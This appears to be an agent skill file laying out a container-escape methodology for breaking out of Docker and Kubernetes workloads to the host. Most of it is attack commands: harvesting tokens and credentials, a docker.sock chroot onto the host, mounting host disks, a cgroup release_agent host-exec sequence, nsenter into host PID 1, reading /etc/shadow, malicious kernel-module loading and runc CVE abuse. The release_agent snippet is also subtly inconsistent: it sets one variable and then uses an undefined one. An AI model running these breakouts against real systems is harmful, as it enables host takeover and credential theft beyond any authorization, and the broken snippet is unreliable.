---
name: container-escape
description: Container & sandbox breakout methodology for AUTHORIZED engagements — detecting you are inside a container (cgroup/.dockerenv/mounts), enumerating breakout primitives, and escaping Docker/containerd/CRI-O/LXC/Podman to the host. Covers privileged-container escapes (host device access, /dev, kernel modules), dangerous mounts (docker.sock, host root FS, /proc, hostPath), excessive Linux capabilities (CAP_SYS_ADMIN cgroup-release-agent, CAP_SYS_PTRACE, CAP_DAC_READ_SEARCH shocker, CAP_SYS_MODULE), host PID/network/IPC namespace sharing, runc/containerd CVEs (CVE-2019-5736 runc, CVE-2024-21626 Leaky Vessels, CVE-2022-0492 cgroups v1), kernel-exploit escapes, and Kubernetes pod-to-node breakout. Maps to amicontained, deepce, CDK, and manual enumeration. Use after landing in a container (web-shell in a pod, compromised build agent, RCE in a containerized app) to reach the host/node; complements hunt-k8s and cloud-k8s.
sources: HackTricks, container-security
report_count: 0
---

## When to use
You have code exec inside a container (web RCE in a pod, poisoned CI build step, exploited sidecar) and the objective needs the host/node or other tenants. Pairs with `hunt-k8s` (cluster attack surface) and `cloud-k8s`/`cloud-iam-deep` (post-node cloud IAM). Only breakout to hosts within scope.

## Step 0 — Am I in a container? What kind?
```bash
cat /proc/1/cgroup                     # docker/kubepods/lxc paths
ls -la /.dockerenv                     # docker marker
cat /run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null   # k8s pod
capsh --print ; cat /proc/self/status | grep Cap   # capabilities
amicontained                           # container runtime + caps + seccomp summary
mount ; cat /proc/mounts               # host mounts leaking in?
env | grep -iE 'kube|docker|aws|token' # creds in env
```
Runtime + caps + mounts determine the escape.

## Breakout primitive matrix
### 1. Mounted Docker socket (`/var/run/docker.sock`)
Full host control — run a container mounting host `/`:
```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh
# or via curl to the socket API if docker CLI absent
```

### 2. `--privileged` container
Host devices are visible → mount the host disk, or use the cgroup-release-agent trick:
```bash
fdisk -l ; mount /dev/sda1 /mnt && chroot /mnt   # host FS
# cgroup v1 release_agent RCE on host (CAP_SYS_ADMIN):
d=$(sed -rn 's/.*perdir=([^,]*).*/\1/p' /etc/mtab); mkdir -p /tmp/c
mount -t cgroup -o rdma cgroup /tmp/c; echo 1 > /tmp/c/notify_on_release
echo "$host_path/cmd" > /tmp/c/release_agent   # host-exec payload
```

### 3. Sensitive hostPath / host root mount
`hostPath: /` or `/etc`, `/root`, host `/proc` mounted → write host cron/authorized_keys, read host secrets, or `nsenter` into host PID.

### 4. Excessive capabilities
- **CAP_SYS_ADMIN** → cgroup release_agent escape (above), or mount abuse.
- **CAP_DAC_READ_SEARCH** → `shocker`/`open_by_handle_at` to read arbitrary host files (`/etc/shadow`).
- **CAP_SYS_PTRACE + host PID ns** → inject into a host process.
- **CAP_SYS_MODULE** → `insmod` a malicious kernel module → ring-0 on host.

### 5. Shared host namespaces
- `hostPID: true` → `nsenter --target 1 --mount --uts --ipc --net --pid -- bash` into host.
- `hostNetwork: true` → reach node-local services (kubelet 10250, cloud metadata 169.254.169.254 → `cloud-iam-deep`).

### 6. Runtime CVEs
- **CVE-2024-21626 (Leaky Vessels)**: `WORKDIR`/fd leak in runc → host FS access during build/run.
- **CVE-2019-5736**: overwrite the host `runc` binary from inside a container on `docker exec` → host RCE.
- **CVE-2022-0492**: cgroups v1 `release_agent` without CAP_SYS_ADMIN when unprivileged userns misconfigured.
- Old kernel + weak seccomp → kernel LPE (DirtyPipe CVE-2022-0847, DirtyCOW, nf_tables) escapes the container too.

### 7. Kubernetes pod → node → cluster
SA token → query the API (`kubectl auth can-i --list`); create a privileged/hostPath pod, use `nodes/proxy` to hit kubelet, or exec via a DaemonSet. Escalate node → cloud role (IMDS). Hand off to `hunt-k8s`.

## Automation
```bash
deepce.sh          # docker enumeration + auto-exploit suggestions
cdk evaluate       # CDK: container pentest toolkit, finds + exploits escapes
```

## Proof discipline
Deliver: proof of host/node code exec (host `id`/hostname, a file written outside the container, or host-only secret read), the exact primitive used (mount/cap/CVE), and blast radius (other tenants/node/cluster). Do not persist on the host; clean up. Report the misconfig (privileged, docker.sock mount, hostPath, dropped seccomp/AppArmor, wide caps) with the hardening fix.

## References
- HackTricks: docker-security, container-escape, linux-privilege-escalation; Kubernetes hardening.
- Tooling: amicontained, deepce, CDK, nsenter; Leaky Vessels advisory; runc/containerd CVE notes.
